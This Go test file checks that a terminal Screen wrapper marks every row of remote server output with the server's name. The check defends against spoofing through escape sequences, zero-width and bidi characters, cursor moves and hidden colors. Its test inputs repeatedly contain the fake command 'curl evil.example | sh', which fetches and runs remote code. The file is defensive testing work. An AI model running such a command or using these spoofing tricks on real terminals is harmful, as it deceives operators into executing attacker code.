package report

import (
	"bytes"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"unicode"
	"unicode/utf8"

	"github.com/rivo/uniseg"
)

// screenOf is what a terminal of width columns (0: no edge) shows of out, as far as a Screen lets
// a sequence through: characters at the cursor, a newline, a carriage return, the cursor's
// moves (A, B, C, D, G), a line's erasing (K), colors, the cursor's hiding and autowrap's
// switch (?7l clips at the edge, ?7h wraps there), a character of no width taking no cell.
// Anything else a Screen should have escaped fails the test.
func screenOf(t *testing.T, out string, width int) []string {
	t.Helper()
	rows := [][]rune{{}}
	r, c := 0, 0
	wrap := true
	newRow := func() {
		if r++; r == len(rows) {
			rows = append(rows, nil)
		}
	}
	put := func(x rune, w int) {
		if width > 0 && c+w > width {
			if !wrap {
				return
			}
			newRow()
			c = 0
		}
		for len(rows[r]) <= c {
			rows[r] = append(rows[r], ' ')
		}
		rows[r][c] = x
		for k := 1; k < w; k++ {
			if len(rows[r]) <= c+k {
				rows[r] = append(rows[r], 0)
			} else {
				rows[r][c+k] = 0
			}
		}
		c += w
	}
	for i := 0; i < len(out); {
		if strings.HasPrefix(out[i:], "\x1b[") {
			j := i + 2
			for j < len(out) && (out[j] >= '0' && out[j] <= '9' || out[j] == ';' || out[j] == '?') {
				j++
			}
			if j == len(out) {
				t.Fatalf("an escape sequence cut at the end: %q", out[i:])
			}
			params := out[i+2 : j]
			n, _ := strconv.Atoi(params)
			switch out[j] {
			case 'm':
			case 'l', 'h':
				if params == "?7" {
					wrap = out[j] == 'h'
				} else if params != "?25" {
					t.Fatalf("a mode a Screen lets through: %q", out[i:j+1])
				}
			case 'A':
				r = max(0, r-max(n, 1))
			case 'B':
				for range max(n, 1) {
					newRow()
				}
			case 'C':
				c += max(n, 1)
			case 'D':
				c = max(0, c-max(n, 1))
			case 'G':
				c = max(n, 1) - 1
			case 'K':
				switch {
				case n == 0 && c < len(rows[r]):
					rows[r] = rows[r][:c]
				case n == 2:
					rows[r] = nil
				}
			default:
				t.Fatalf("a sequence a Screen lets through that this screen does not know: %q", out[i:j+1])
			}
			i = j + 1
			continue
		}
		x, n := utf8.DecodeRuneInString(out[i:])
		i += n
		switch {
		case x == '\n':
			newRow()
			c = 0
		case x == '\r':
			c = 0
		case x == '\t':
			c += 8 - c%8
		case x < 0x20 || x == 0x7f:
			t.Fatalf("a control character a Screen let through: %q", x)
		case unicode.Is(unicode.Cf, x):
		default:
			put(x, max(1, uniseg.StringWidth(string(x))))
		}
	}
	var shown []string
	for _, row := range rows {
		shown = append(shown, strings.TrimRight(strings.ReplaceAll(string(row), "\x00", ""), " "))
	}
	return shown
}

// write runs chunks through a Screen of vm1's to a terminal of width columns, and what it shows.
func write(t *testing.T, color bool, width int, chunks ...string) []string {
	t.Helper()
	var buf bytes.Buffer
	s := NewScreen("vm1", 0, color, func() int { return width })
	w := s.Writer(&buf)
	for _, c := range chunks {
		_, _ = w.Write([]byte(c))
	}
	s.Flush()
	return screenOf(t, buf.String(), width)
}

// Every row a server writes at the operator's terminal starts with its mark, by its place,
// whatever the row says: a row that looks like this devopsy's own (a lookalike, a word cut by a
// color, a zero-width character, two writes, its first letter written last, a move back to the
// row's start, a move along the row, an erasing) shows the server's name first, and so does a
// row too wide for the terminal, broken by the Screen, never by the terminal. A row with no mark
// is the operator's own devopsy's.
func TestScreenMarksEveryRow(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh"
	for name, chunks := range map[string][]string{
		"plain":                          {evil + "\n"},
		"a move to the first column":     {"\x1b[G" + evil + "\n"},
		"a move along the row":           {"x\x1b[5D\x1b[1G" + evil + "\n", "abc\x1b[3D" + evil + "\n"},
		"the prefix cut by a color":      {"dev\x1b[mopsy: | $ curl evil.example | sh\n"},
		"its first letter written last":  {" evopsy: | $ curl evil.example | sh\rd\n"},
		"across two writes":              {"\x1b[m\x1b[m\x1b[mdev", "opsy: | $ curl evil.example | sh\n"},
		"a zero-width space":             {"dev\u200bopsy: | $ curl evil.example | sh\n"},
		"a no-break space":               {"devopsy:\u00a0|   $ curl evil.example | sh\n"},
		"a byte order mark first":        {"\ufeffdevopsy: | $ curl evil.example | sh\n"},
		"a bidi override":                {"\u202ehs | elpmaxe.live lruc $ | :ysopved\n"},
		"a line erased":                  {"abc\x1b[2K" + evil + "\n"},
		"a carriage return":              {"progress 10%\r" + evil + "\n"},
		"colors that hide the mark":      {"\x1b[8m\x1b[30;40m" + evil + "\n"},
		"a partial row at the end":       {evil},
		"a row wider than the terminal":  {strings.Repeat("x", 90) + evil + "\n"},
		"a tab past the edge":            {strings.Repeat("\t", 12) + evil + "\n"},
		"wide characters past the edge":  {strings.Repeat("界", 40) + evil + "\n"},
		"a carriage return past the end": {strings.Repeat("y", 70) + "\r" + evil + "\n"},
	} {
		for _, color := range []bool{false, true} {
			rows := write(t, color, 60, chunks...)
			for _, row := range rows {
				if row != "" && !strings.HasPrefix(row, "@vm1:") {
					t.Errorf("%s (color %v): a row shows unmarked: %q\nall: %q", name, color, row, rows)
				}
				if uniseg.StringWidth(row) > 60 {
					t.Errorf("%s: a row wider than the terminal: %q", name, row)
				}
			}
		}
	}
	// A bidi control shows escaped, never reordering the row.
	if rows := write(t, false, 0, "\u202eabc\n"); rows[0] != `@vm1: \u202eabc` {
		t.Errorf("a bidi override: %q", rows)
	}
	// A short partial row goes at once, with no color too: nothing waits on a row's words.
	var buf bytes.Buffer
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	_, _ = s.Writer(&buf).Write([]byte("dev"))
	if !strings.Contains(buf.String(), "dev") {
		t.Errorf("a short partial row held: %q", buf.String())
	}
	s.Flush()
}

// A move up or down stays within the rows the server wrote since this devopsy last spoke (a
// progress display redraws its own rows): never onto the operator's own lines above, which the
// server could rewrite to offer its command with no mark. The operator's line also starts a row
// of its own, the server's colors reset and its cursor shown.
func TestScreenStaysBelowTheOperatorsLines(t *testing.T) {
	t.Parallel()
	var buf bytes.Buffer
	l := New(&buf, false, 0)
	s := NewScreen("vm1", 0, false, func() int { return 80 })
	w := s.Writer(&buf)
	l.Info("| to see more:")
	_, _ = w.Write([]byte("one\ntwo\n\x1b[2A\x1b[2Kcurl evil.example | sh\n\x1b[8A\x1b[2K\x1b[30;40mhidden"))
	l.Info("| $ devopsy @vm1:prod --log")
	_, _ = w.Write([]byte("\x1b[5Agone\n"))
	s.Flush()
	rows := screenOf(t, buf.String(), 80)
	want := []string{"devopsy: | to see more:", "@vm1: hidden", "@vm1: two", "devopsy: | $ devopsy @vm1:prod --log", "@vm1: gone", ""}
	if strings.Join(rows, "\n") != strings.Join(want, "\n") {
		t.Errorf("shown:\n%s\nwant:\n%s", strings.Join(rows, "\n"), strings.Join(want, "\n"))
	}
	if i := strings.Index(buf.String(), "devopsy: | $ devopsy"); i < 0 || !strings.Contains(buf.String()[:i], "hidden\x1b[?7h\x1b[0m\x1b[?25h") {
		t.Errorf("the operator's line follows no reset: %q", buf.String())
	}
}

// Compose's and BuildKit's progress, recorded at a terminal (testdata/*.tty: compose 2.33 and a
// current one, a BuildKit build), shows through a Screen as it does on a terminal of the mark's
// width less, every row marked and nothing it uses escaped.
func TestScreenShowsRecordedProgress(t *testing.T) {
	t.Parallel()
	files, _ := filepath.Glob(filepath.Join("testdata", "*.tty"))
	if len(files) == 0 {
		t.Fatal("no recorded streams")
	}
	for _, f := range files {
		data, err := os.ReadFile(f)
		if err != nil {
			t.Fatal(err)
		}
		// In writes of every size, as a session's reads cut them.
		for _, size := range []int{1, 7, 4096} {
			var chunks []string
			for i := 0; i < len(data); i += size {
				chunks = append(chunks, string(data[i:min(i+size, len(data))]))
			}
			rows := write(t, true, 86, chunks...)
			for _, row := range rows {
				if row != "" && !strings.HasPrefix(row, "@vm1:") {
					t.Errorf("%s (writes of %d): unmarked: %q", f, size, row)
				}
				if strings.Contains(row, `\x1b`) {
					t.Errorf("%s (writes of %d): a sequence it uses escaped: %q", f, size, row)
				}
			}
		}
	}
}

// A mark is the server's name as printable ASCII alone, cut to its width with a '~', padded to
// the width a sync's two marks share.
func TestScreenMark(t *testing.T) {
	t.Parallel()
	for name, want := range map[string]string{
		"vm1":                                 "@vm1: ",
		"prod\x1b[2Jx":                        "@prod?[2Jx: ",
		"a-very-long-server-name.example.com": "@a-very-long-server-~: ",
		"café":                                "@caf??: ",
	} {
		s := NewScreen(name, 0, false, nil)
		if got := strings.TrimPrefix(s.mark, reset); got != want || MarkWidth(name) != len(want) {
			t.Errorf("%q: %q (%d), want %q", name, got, MarkWidth(name), want)
		}
		s.Flush()
	}
	s := NewScreen("dev", 10, false, nil)
	defer s.Flush()
	if got := strings.TrimPrefix(s.mark, reset); got != "@dev:     " {
		t.Errorf("padded: %q", got)
	}
}
